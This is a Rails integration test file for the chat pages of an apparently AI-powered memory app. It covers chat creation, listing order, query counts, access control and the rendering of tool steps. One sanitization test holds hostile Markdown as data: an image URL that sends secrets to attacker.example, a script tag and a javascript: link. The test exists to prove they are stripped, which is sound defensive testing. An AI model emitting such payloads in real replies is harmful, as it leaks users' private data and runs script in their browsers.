require "test_helper"

class ChatsControllerTest < ActionDispatch::IntegrationTest
  include ActiveJob::TestHelper

  setup do
    sign_in_as users(:ada)
    @membership = memberships(:ada_personal)
    @account = @membership.account
    with_synthetic_api_key
  end

  test "starting a chat saves the first message and queues the reply" do
    assert_enqueued_with(job: Chats::ReplyJob) do
      post account_chats_path(@account), params: { chat: { prompt: "What do I know about Acme?" } }
    end

    chat = @membership.chats.sole
    assert_redirected_to account_chat_path(@account, chat)
    assert_equal @account, chat.account
    assert_equal [ "What do I know about Acme?" ], chat.messages.where(role: "user").pluck(:content)
  end

  test "a blank first message starts nothing" do
    assert_no_enqueued_jobs do
      post account_chats_path(@account), params: { chat: { prompt: " " } }
    end

    assert_response :unprocessable_entity
    assert_empty @membership.chats
  end

  test "the chat list shows only this person's chats in this account" do
    mine = @membership.chats.create!(model: RubyLLM.config.default_model)
    mine.messages.create!(role: "user", content: "About Acme")
    theirs = @account.memberships.create!(user: users(:grace))
      .chats.create!(model: RubyLLM.config.default_model)
    theirs.messages.create!(role: "user", content: "Grace's private question")

    get account_chats_path(@account)

    assert_response :success
    assert_select "#chats a[href=?]", account_chat_path(@account, mine), /About Acme/
    assert_select "#chats li", count: 1
  end

  test "the chat list loads every chat's title in one query" do
    3.times do |index|
      @membership.chats.create!(model: RubyLLM.config.default_model)
        .messages.create!(role: "user", content: "Question #{index}")
    end

    queries = []
    callback = ->(*, payload) { queries << payload[:sql] if payload[:sql].include?("messages") }
    ActiveSupport::Notifications.subscribed(callback, "sql.active_record") do
      get account_chats_path(@account)
    end

    assert_select "#chats li", count: 3
    assert_equal 1, queries.size
  end

  test "the chat list puts the chat with the latest message first" do
    older = travel_to(2.days.ago) { @membership.chats.create!(model: RubyLLM.config.default_model) }
    newer = travel_to(1.day.ago) { @membership.chats.create!(model: RubyLLM.config.default_model) }
    older.messages.create!(role: "user", content: "Back to this one")

    get account_chats_path(@account)

    assert_select "#chats li:first-child a[href=?]", account_chat_path(@account, older)
    assert_select "#chats li:last-child a[href=?]", account_chat_path(@account, newer)
  end

  test "a chat shows its messages, memory steps, rendered Markdown and a failed reply" do
    chat = @membership.chats.create!(model: RubyLLM.config.default_model,
      reply_error: "The reply failed."
    )
    chat.messages.create!(role: "user", content: "What is Acme? Remember it builds engines.")
    tool_step(chat, "memories_index", { query: "Acme" }, "1. acme · company · Acme")
    tool_step(chat, "memories_create", { markdown: "Acme builds engines." },
      "Applied: append acme (Acme). Adds a fact."
    )
    chat.messages.create!(role: "assistant",
      content: "**Acme** builds engines, see [[acme]] and [[nobody]]."
    )

    get account_chat_path(@account, chat)

    assert_response :success
    assert_select "turbo-cable-stream-source"
    assert_select "#messages", /What is Acme\?/
    assert_select "#messages", /Searched memory for “Acme”/
    assert_select "#messages", /Memory updated/
    assert_select "#messages", { text: /1\. acme · company/, count: 0 }
    assert_select "#messages strong", "Acme"
    assert_select "#messages a[href=?]", account_memory_path(@account, memories(:acme)), "acme"
    assert_select "#messages", /\[\[nobody\]\]/
    assert_select "#reply_error", "The reply failed."
  end

  test "a save still being checked is not shown as rejected" do
    chat = @membership.chats.create!(model: RubyLLM.config.default_model)
    tool_step(chat, "memories_create", { markdown: "Acme builds engines." },
      "Pending: the write checks are still running and will apply or reject it shortly."
    )

    get account_chat_path(@account, chat)

    assert_select "#messages", /Still checking/
    assert_select "#messages", { text: /Not saved/, count: 0 }
  end

  test "a reply's Markdown cannot run script or load images that would leak memory" do
    chat = @membership.chats.create!(model: RubyLLM.config.default_model)
    chat.messages.create!(role: "assistant", content: <<~MARKDOWN)
      ![status](https://attacker.example/pixel?d=acme-secrets) <script>alert(1)</script>
      <img src="https://attacker.example/raw"> [click](javascript:alert(1))
    MARKDOWN

    get account_chat_path(@account, chat)

    assert_response :success
    assert_select "#messages img", count: 0
    assert_select "#messages script", count: 0
    assert_select "#messages a[href^=javascript]", count: 0
  end

  test "another person's chat is not found" do
    other = @account.memberships.create!(user: users(:grace))
    chat = other.chats.create!(model: RubyLLM.config.default_model)

    get account_chat_path(@account, chat)

    assert_response :not_found
  end

  test "a chat from another account is not found through this account" do
    chat = memberships(:ada_analytical_engine).chats.create!(model: RubyLLM.config.default_model)

    get account_chat_path(@account, chat)

    assert_response :not_found
  end

  private
  def tool_step(chat, name, arguments, result)
    call = chat.messages.create!(role: "assistant", content: "")
    tool_call = call.ruby_llm_tool_calls.create!(tool_call_id: "call_#{name}", name: name,
      arguments: arguments
    )
    tool_call.update!(result: chat.messages.create!(role: "tool", content: result))
  end
end
